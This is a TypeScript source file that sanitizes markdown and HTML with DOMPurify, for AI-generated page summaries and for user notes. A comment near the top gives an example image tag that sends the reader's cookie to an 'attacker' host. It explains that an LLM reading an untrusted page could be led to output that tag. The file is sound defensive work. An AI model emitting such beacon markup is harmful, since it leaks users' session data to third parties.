import DOMPurify from "isomorphic-dompurify";
import { marked } from "marked";

marked.setOptions({ gfm: true, breaks: true });

// No <img>/<figure> — markdown summaries come from an LLM consuming an
// untrusted page. Allowing img turns the renderer into a beacon channel:
// `<img src="http://attacker/?cookie=…">` would pixel-fire from the
// reader's browser. Anthropic summaries don't realistically need
// images. Reintroduce via a server-proxied <img> if you ever do.
const ALLOWED_TAGS = [
  "h1",
  "h2",
  "h3",
  "h4",
  "h5",
  "h6",
  "p",
  "br",
  "hr",
  "ul",
  "ol",
  "li",
  "blockquote",
  "pre",
  "code",
  "em",
  "strong",
  "i",
  "b",
  "u",
  "a",
  "table",
  "thead",
  "tbody",
  "tr",
  "th",
  "td",
  "div",
  "span",
];
const ALLOWED_ATTR = ["href", "title"];

/**
 * Renders user-supplied markdown to safe HTML. Used for AI summary
 * display. DOMPurify's URI scheme allowlist drops `javascript:` and
 * `data:` automatically.
 */
export function renderMarkdownToSafeHtml(md: string): string {
  const rawHtml = marked.parse(md, { async: false }) as string;
  return DOMPurify.sanitize(rawHtml, {
    ALLOWED_TAGS,
    ALLOWED_ATTR,
    // Only http(s), mailto, and intra-doc anchors. Drops javascript:,
    // data:, file:, blob: — DOMPurify's default scheme allowlist is more
    // permissive than we want.
    ALLOWED_URI_REGEXP: /^(https?:|mailto:|#)/i,
    FORBID_TAGS: [
      "script",
      "iframe",
      "object",
      "embed",
      "form",
      "input",
      "style",
      "link",
      "img",
      "figure",
    ],
    ALLOW_DATA_ATTR: false,
  });
}

/**
 * Sanitizes TipTap-emitted HTML for storage. TipTap parses through
 * a schema-restricted pipeline client-side, but a malicious client
 * could POST raw HTML directly. Keep the allowlist tight; we render
 * back through TipTap on read and never inject the stored HTML
 * with `dangerouslySetInnerHTML`, but exports go through
 * `htmlToMarkdown` so server-side sanitization is the durable
 * defense.
 */
export function sanitizeNoteHtml(html: string): string {
  return DOMPurify.sanitize(html, {
    ALLOWED_TAGS: [
      "p",
      "br",
      "hr",
      "ul",
      "ol",
      "li",
      "blockquote",
      "pre",
      "code",
      "em",
      "strong",
      "i",
      "b",
      "u",
      "a",
      "h1",
      "h2",
      "h3",
      "h4",
      "h5",
      "h6",
    ],
    ALLOWED_ATTR: ["href", "title"],
    ALLOWED_URI_REGEXP: /^(https?:|mailto:|#|\/)/i,
    FORBID_TAGS: [
      "script",
      "iframe",
      "object",
      "embed",
      "form",
      "input",
      "style",
      "link",
      "img",
    ],
    ALLOW_DATA_ATTR: false,
  });
}
